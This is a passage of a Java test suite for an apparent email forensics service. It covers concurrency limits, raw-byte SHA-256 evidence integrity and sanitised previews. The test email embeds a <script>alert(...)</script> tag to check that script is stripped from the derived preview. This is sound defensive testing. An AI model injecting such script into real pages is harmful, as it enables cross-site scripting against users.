        // maxConcurrentAnalyses=1, maxConcurrentBatches=1, acquireTimeout=80ms,
        // lookupCore=1, lookupMax=1, lookupQueue=2, lookupTimeout=90ms, totalTimeout=500ms
        AnalysisResourceCoordinator coordinator = new AnalysisResourceCoordinator(
                1, 1, 80L, 1, 1, 2, 90L, 500L, 1_000L, 200L
        );

        ExecutorService callerPool = Executors.newFixedThreadPool(2);
        try {
            // 1. Lookup executor saturation + per-task timeout + cooperative thread interruption
            CountDownLatch workerStarted = new CountDownLatch(1);
            CountDownLatch workerInterrupted = new CountDownLatch(1);
            CountDownLatch releaseQueued = new CountDownLatch(1);

            // Task #1 occupies the single worker thread and stalls until timed out & cancelled
            LookupHandle<String> stalledHandle = coordinator.submitLookup(
                    () -> {
                        workerStarted.countDown();
                        try {
                            Thread.sleep(5_000L);
                            return "UNEXPECTED_SUCCESS";
                        } catch (InterruptedException ie) {
                            workerInterrupted.countDown();
                            Thread.currentThread().interrupt();
                            throw ie;
                        }
                    },
                    () -> "SATURATED",
                    () -> "TIMED_OUT"
            );
            assertThat(workerStarted.await(2, TimeUnit.SECONDS)).isTrue();

            // Tasks #2 and #3 fill the bounded ArrayBlockingQueue(2)
            LookupHandle<String> queued1 = coordinator.submitLookup(
                    () -> { releaseQueued.await(2, TimeUnit.SECONDS); return "Q1"; },
                    () -> "SATURATED", () -> "TIMED_OUT"
            );
            LookupHandle<String> queued2 = coordinator.submitLookup(
                    () -> { releaseQueued.await(2, TimeUnit.SECONDS); return "Q2"; },
                    () -> "SATURATED", () -> "TIMED_OUT"
            );

            // Task #4 exceeds (maxPoolSize=1 + queueCapacity=2) -> AbortPolicy triggers deterministic saturation fallback!
            LookupHandle<String> saturated = coordinator.submitLookup(
                    () -> "NEVER_RUNS",
                    () -> "SATURATED_FALLBACK",
                    () -> "TIMED_OUT"
            );
            assertThat(coordinator.getRejectedLookupCount()).isEqualTo(1L);
            assertThat(coordinator.awaitLookup(saturated, coordinator.newEnrichmentDeadlineNanos()))
                    .isEqualTo("SATURATED_FALLBACK");

            // Awaiting Task #1 enforces the 90ms per-operation timeout and calls Future.cancel(true), interrupting the stalled thread
            String stalledOutcome = coordinator.awaitLookup(stalledHandle, coordinator.newEnrichmentDeadlineNanos());
            assertThat(stalledOutcome).isEqualTo("TIMED_OUT");
            assertThat(coordinator.getTimedOutLookupCount()).isGreaterThanOrEqualTo(1L);
            assertThat(workerInterrupted.await(2, TimeUnit.SECONDS)).isTrue();

            // Clean up queued tasks
            AnalysisResourceCoordinator.cancelAll(List.of(queued1, queued2));
            releaseQueued.countDown();

            // 2. Concurrent analysis Semaphore saturation -> HTTP 429 ResourceLimitExceededException + full permit recovery
            CountDownLatch slotHeld = new CountDownLatch(1);
            CountDownLatch releaseSlot = new CountDownLatch(1);
            Future<String> holder = callerPool.submit(() -> coordinator.executeAnalysisBounded(() -> {
                slotHeld.countDown();
                releaseSlot.await(3, TimeUnit.SECONDS);
                return "COMPLETED_FIRST";
            }));
            assertThat(slotHeld.await(2, TimeUnit.SECONDS)).isTrue();
            assertThat(coordinator.getAvailableAnalysisPermits()).isZero();

            // Second concurrent analysis must fail fast after ~80ms acquire timeout with ResourceLimitExceededException -> HTTP 429
            assertThatThrownBy(() -> coordinator.executeAnalysisBounded(() -> "SECOND"))
                    .isInstanceOf(ResourceLimitExceededException.class)
                    .hasMessageContaining("maximum number of concurrent analyses");

            GlobalApiExceptionHandler advice = new GlobalApiExceptionHandler();
            assertThat(advice.handleResourceLimitExceeded(new ResourceLimitExceededException("Busy")).getStatusCode().value())
                    .isEqualTo(429);

            // Release first analysis and confirm permit returns cleanly and subsequent work succeeds
            releaseSlot.countDown();
            assertThat(holder.get(2, TimeUnit.SECONDS)).isEqualTo("COMPLETED_FIRST");
            assertThat(coordinator.getAvailableAnalysisPermits()).isEqualTo(1);
            assertThat(coordinator.executeAnalysisBounded(() -> "RECOVERED")).isEqualTo("RECOVERED");

            // 3. Predictable two-phase shutdown rejects new work cleanly
            coordinator.close();
            assertThat(coordinator.isShutdown()).isTrue();
            assertThatThrownBy(() -> coordinator.executeAnalysisBounded(() -> "AFTER_SHUTDOWN"))
                    .isInstanceOf(ResourceLimitExceededException.class)
                    .hasMessageContaining("shutting down");
        } finally {
            coordinator.close();
            callerPool.shutdownNow();
        }
    }

    // =========================================================================
    // 4. FORENSIC INTEGRITY (PRE-DECODING RAW BYTE SHA-256 & WRITE-ONCE EVIDENCE)
    // =========================================================================

    @Test
    void originalArtifactSha256IsComputedOverRawBytesBeforeDecodingAndPreservedImmutably() throws Exception {
        String csrf = fetchCsrfToken();

        // Build raw .eml bytes containing:
        // - Leading UTF-8 BOM (0xEF 0xBB 0xBF) — stripped during derived header splitting
        // - Non-UTF-8 single-byte ISO-8859-1 / Windows-1252 octets (0xE8 'è', 0xF0 'ð', 0x93/0x94 smart quotes)
        //   which naive UTF-8 decoding would corrupt into 3-byte U+FFFD (0xEF 0xBF 0xBD)!
        // - Mixed CRLF (\r\n) and bare CR (\r) line endings — normalized to LF during parsing
        // - Active <script> tag — stripped from derived htmlBodyPreview
        ByteArrayOutputStream rawOut = new ByteArrayOutputStream();
        rawOut.write(new byte[]{(byte) 0xEF, (byte) 0xBB, (byte) 0xBF}); // UTF-8 BOM
        rawOut.write("From: \"Forensic Sender\" <sender@legacy-mta.example>\r\n".getBytes(StandardCharsets.US_ASCII));
        rawOut.write("To: analyst@kompanija.rs\r\n".getBytes(StandardCharsets.US_ASCII));
        rawOut.write("Received: from gw.kompanija.rs ([10.20.30.40])\r\n\tby store.kompanija.rs; Sun, 06 Dec 2026 20:15:00 +0100\r\n"
                .getBytes(StandardCharsets.US_ASCII));
        rawOut.write("Subject: Legacy 8-bit header ".getBytes(StandardCharsets.US_ASCII));
        rawOut.write(new byte[]{(byte) 0x93, (byte) 0xE8, (byte) 0xF0, (byte) 0x94}); // Invalid UTF-8 byte sequence!
        rawOut.write("\r\nMIME-Version: 1.0\rContent-Type: text/html; charset=\"ISO-8859-1\"\r\n\r\n"
                .getBytes(StandardCharsets.US_ASCII));
        rawOut.write("<html><body><p>Original body byte: ".getBytes(StandardCharsets.US_ASCII));
        rawOut.write(new byte[]{(byte) 0xE8});
        rawOut.write("</p><script>alert('strip-only-in-derived-preview')</script></body></html>\r\n"
                .getBytes(StandardCharsets.US_ASCII));

        byte[] originalWireBytes = rawOut.toByteArray();

        // Reference SHA-256 calculated directly via JCA MessageDigest over untouched originalWireBytes
        String expectedRawSha256 = HexFormat.of().formatHex(
                MessageDigest.getInstance("SHA-256").digest(originalWireBytes));

        // Prove that naive UTF-8 String decoding WOULD have produced a DIFFERENT (corrupted) SHA-256
        String corruptedUtf8Sha256 = HexFormat.of().formatHex(
                MessageDigest.getInstance("SHA-256").digest(
                        new String(originalWireBytes, StandardCharsets.UTF_8).getBytes(StandardCharsets.UTF_8)));
        assertThat(corruptedUtf8Sha256).isNotEqualTo(expectedRawSha256);

        // Upload raw bytes via REST multipart endpoint
        MockMultipartFile upload = new MockMultipartFile(
                "file", "evidence-latin1.eml", "message/rfc822", originalWireBytes);
        String responseJson = mvc.perform(multipart("/api/analyze/file")
                        .file(upload)
                        .param("airGapped", "true")
                        .header("X-CSRF-Token", csrf))
                .andExpect(status().isOk())
                .andReturn().getResponse().getContentAsString(StandardCharsets.UTF_8);

        var tree = mapper.readTree(responseJson);
        String reportedSha256 = tree.path("sha256").asText();
        String caseId = tree.path("caseId").asText();

        // 1. Reported SHA-256 and Case ID match the EXACT raw wire bytes (not UTF-8 decoded or LF-normalized text)
        assertThat(reportedSha256).isEqualTo(expectedRawSha256);
        assertThat(caseId).isEqualTo("CASE-" + expectedRawSha256.substring(0, 12).toUpperCase());

        // 2. Derived preview is sanitized (<script> stripped), proving derived representations are separated
        assertThat(tree.path("htmlBodyPreview").asText().toLowerCase()).doesNotContain("<script");

        // 3. Preserved original evidence in evidence/CASE-<ID>.eml is byte-for-byte identical to originalWireBytes
        byte[] preservedBeforeMutation = caseManagementService.getOriginalArtifactBytes(caseId).orElseThrow();
        assertThat(preservedBeforeMutation).isEqualTo(originalWireBytes);

        // 4. Perform PII redaction, verdict update, and analyst note addition — original evidence must remain untouched!
        mvc.perform(post("/api/redact")
                        .header("X-CSRF-Token", csrf)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(responseJson))
                .andExpect(status().isOk());

        mvc.perform(put("/api/cases/" + caseId + "/verdict")
                        .header("X-CSRF-Token", csrf)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"investigationStatus\":\"IN_REVIEW\",\"analystVerdict\":\"SUSPICIOUS\",\"reasoning\":\"Verified raw hash\"}"))
                .andExpect(status().isOk());

        mvc.perform(post("/api/cases/" + caseId + "/notes")
                        .header("X-CSRF-Token", csrf)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"author\":\"Forensic Auditor\",\"content\":\"Chain of custody verified\"}"))
                .andExpect(status().isOk());

        byte[] preservedAfterMutations = caseManagementService.getOriginalArtifactBytes(caseId).orElseThrow();
        assertThat(preservedAfterMutations).isEqualTo(originalWireBytes);

        // Clean up test case (and verify evidence file is also cleaned on explicit case deletion)
        mvc.perform(delete("/api/cases/" + caseId).header("X-CSRF-Token", csrf))
                .andExpect(status().isNoContent());
        assertThat(caseManagementService.getOriginalArtifactBytes(caseId)).isEmpty();
    }

    // =========================================================================
    // TEST DOUBLES FOR PINNED SOCKET & TLS INSPECTION
    // =========================================================================

    private static byte[] buildSimpleZip(String entryName, byte[] payload) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        try (ZipOutputStream zos = new ZipOutputStream(baos)) {
            zos.putNextEntry(new ZipEntry(entryName));
            zos.write(payload);
            zos.closeEntry();
        }
        return baos.toByteArray();
    }

    private static org.springframework.web.multipart.MultipartFile createStreamingEmlMultipartFile(
            String filename,
            long declaredSize,
            int actualStreamBytes
    ) {
        byte[] headerPrefix = "From: a@example.com\r\nTo: b@example.com\r\nSubject: Oversized\r\n\r\n"
                .getBytes(StandardCharsets.US_ASCII);
        return new org.springframework.web.multipart.MultipartFile() {
            @Override public String getName() { return "file"; }
            @Override public String getOriginalFilename() { return filename; }
            @Override public String getContentType() { return "message/rfc822"; }
            @Override public boolean isEmpty() { return actualStreamBytes <= 0; }
            @Override public long getSize() { return declaredSize; }
            @Override public byte[] getBytes() { throw new UnsupportedOperationException("Must stream via getInputStream()"); }
            @Override public void transferTo(java.io.File dest) { throw new UnsupportedOperationException(); }
            @Override
            public InputStream getInputStream() {
                return new InputStream() {
                    private int pos = 0;
                    @Override
                    public int read() {
                        if (pos >= actualStreamBytes) return -1;
                        int b = pos < headerPrefix.length ? (headerPrefix[pos] & 0xFF) : 'A';
                        pos++;
                        return b;
                    }
                    @Override
                    public int read(byte[] buf, int off, int len) {
                        if (pos >= actualStreamBytes) return -1;
                        int toCopy = Math.min(len, actualStreamBytes - pos);
                        for (int i = 0; i < toCopy; i++) {
                            buf[off + i] = pos < headerPrefix.length ? headerPrefix[pos] : (byte) 'A';
                            pos++;
                        }
                        return toCopy;
                    }
                };
            }
        };
    }

    private static byte[] buildMinimalPngHeaderWithDimensions(int width, int height) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        // PNG magic signature
        out.write(new byte[]{(byte) 0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A});

        // IHDR chunk (13 bytes)
        ByteArrayOutputStream ihdrData = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(ihdrData);
        dos.writeInt(width);
        dos.writeInt(height);
        dos.writeByte(8); // bit depth
        dos.writeByte(2); // color type RGB
        dos.writeByte(0); // compression
        dos.writeByte(0); // filter
        dos.writeByte(0); // interlace
        dos.flush();
        writePngChunk(out, "IHDR", ihdrData.toByteArray());

        // Minimal 1-byte compressed IDAT + IEND so ImageReader parses header cleanly
        Deflater deflater = new Deflater();
        deflater.setInput(new byte[]{0, 0, 0, 0});
        deflater.finish();
        byte[] comp = new byte[32];
        int len = deflater.deflate(comp);
        deflater.end();
        byte[] idat = new byte[len];
        System.arraycopy(comp, 0, idat, 0, len);
        writePngChunk(out, "IDAT", idat);
        writePngChunk(out, "IEND", new byte[0]);
        return out.toByteArray();
    }

    private static void writePngChunk(OutputStream out, String type, byte[] data) throws IOException {
        DataOutputStream dos = new DataOutputStream(out);
        dos.writeInt(data.length);
        byte[] typeBytes = type.getBytes(StandardCharsets.US_ASCII);
        dos.write(typeBytes);
        dos.write(data);
        CRC32 crc = new CRC32();
        crc.update(typeBytes);
        crc.update(data);
        dos.writeInt((int) crc.getValue());
        dos.flush();
    }

    private static final class FakeConnectedSocket extends Socket {
        private final InetAddress peer;
        private final ByteArrayInputStream in;
        private final ByteArrayOutputStream out;

        FakeConnectedSocket(InetAddress peer, byte[] responseBytes, ByteArrayOutputStream requestSink) {
            this.peer = peer;
            this.in = new ByteArrayInputStream(responseBytes);
            this.out = requestSink;
        }

        @Override public InetAddress getInetAddress() { return peer; }
        @Override public InputStream getInputStream() { return in; }
        @Override public OutputStream getOutputStream() { return out; }
        @Override public void setSoTimeout(int timeout) {}
    }

    private static final class InspectingSslSocketFactory extends SSLSocketFactory {
        private final byte[] responseBytes;
        private final ByteArrayOutputStream requestCapture;
        private final AtomicReference<String> peerHostOut;
        private final AtomicReference<SSLParameters> paramsOut;
        private final AtomicBoolean handshakeStartedOut;

        InspectingSslSocketFactory(
                byte[] responseBytes,
                ByteArrayOutputStream requestCapture,
                AtomicReference<String> peerHostOut,
                AtomicReference<SSLParameters> paramsOut,
                AtomicBoolean handshakeStartedOut
        ) {
            this.responseBytes = responseBytes;
            this.requestCapture = requestCapture;
            this.peerHostOut = peerHostOut;
            this.paramsOut = paramsOut;
            this.handshakeStartedOut = handshakeStartedOut;
        }

        @Override
        public Socket createSocket(Socket s, String host, int port, boolean autoClose) {
            peerHostOut.set(host);
            return new SSLSocket() {
                private SSLParameters sslParams = new SSLParameters();
                private final InputStream in = new ByteArrayInputStream(responseBytes);

                @Override public SSLParameters getSSLParameters() { return sslParams; }
                @Override public void setSSLParameters(SSLParameters params) {
                    this.sslParams = params;
                    paramsOut.set(params);
                }
                @Override public void startHandshake() { handshakeStartedOut.set(true); }
                @Override public InputStream getInputStream() { return in; }
                @Override public OutputStream getOutputStream() { return requestCapture; }
                @Override public void setSoTimeout(int timeout) {}
                @Override public String[] getSupportedCipherSuites() { return new String[0]; }
                @Override public String[] getEnabledCipherSuites() { return new String[0]; }
                @Override public void setEnabledCipherSuites(String[] suites) {}
                @Override public String[] getSupportedProtocols() { return new String[0]; }
                @Override public String[] getEnabledProtocols() { return new String[0]; }
                @Override public void setEnabledProtocols(String[] protocols) {}
                @Override public SSLSession getSession() { return null; }
                @Override public void addHandshakeCompletedListener(HandshakeCompletedListener listener) {}
                @Override public void removeHandshakeCompletedListener(HandshakeCompletedListener listener) {}
                @Override public void setUseClientMode(boolean mode) {}
                @Override public boolean getUseClientMode() { return true; }
                @Override public void setNeedClientAuth(boolean need) {}
                @Override public boolean getNeedClientAuth() { return false; }
                @Override public void setWantClientAuth(boolean want) {}
                @Override public boolean getWantClientAuth() { return false; }
                @Override public void setEnableSessionCreation(boolean flag) {}
                @Override public boolean getEnableSessionCreation() { return true; }
            };
        }

        @Override public String[] getDefaultCipherSuites() { return new String[0]; }
        @Override public String[] getSupportedCipherSuites() { return new String[0]; }
        @Override public Socket createSocket(String host, int port) { throw new UnsupportedOperationException(); }
        @Override public Socket createSocket(String host, int port, InetAddress localHost, int localPort) { throw new UnsupportedOperationException(); }
        @Override public Socket createSocket(InetAddress host, int port) { throw new UnsupportedOperationException(); }
        @Override public Socket createSocket(InetAddress address, int port, InetAddress localAddress, int localPort) { throw new UnsupportedOperationException(); }
    }
}
